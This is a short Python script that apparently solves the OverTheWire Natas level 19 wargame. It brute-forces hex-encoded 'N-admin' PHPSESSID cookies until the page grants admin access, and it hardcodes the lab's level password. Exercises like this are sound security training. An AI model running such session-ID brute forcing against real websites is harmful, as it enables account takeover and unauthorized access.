import requests
from requests.auth import HTTPBasicAuth

user = 'natas19'
password = 'tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr' #change the password inside the single quotes to your one

url = "http://natas19.natas.labs.overthewire.org" 
auth = HTTPBasicAuth('natas19', 'tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr')  #change the password inside the single quotes to your one

max_id = 640

for sessid in range(1, max_id + 1):
    sesstr = f"{sessid}-admin".encode().hex()
    cookies = {"PHPSESSID": str(sesstr)}
    
    r = requests.get(url, cookies=cookies, auth=auth)
    
    if "You are an admin" in r.text:
        print(f"[+] PHPSESSID = {sessid}-admin = {sesstr} - Admin")
        print(r.text)
        break
     
    else:
        print(f"[-] PHPSESSID = {sessid}-admin = {sesstr} - Not admin")
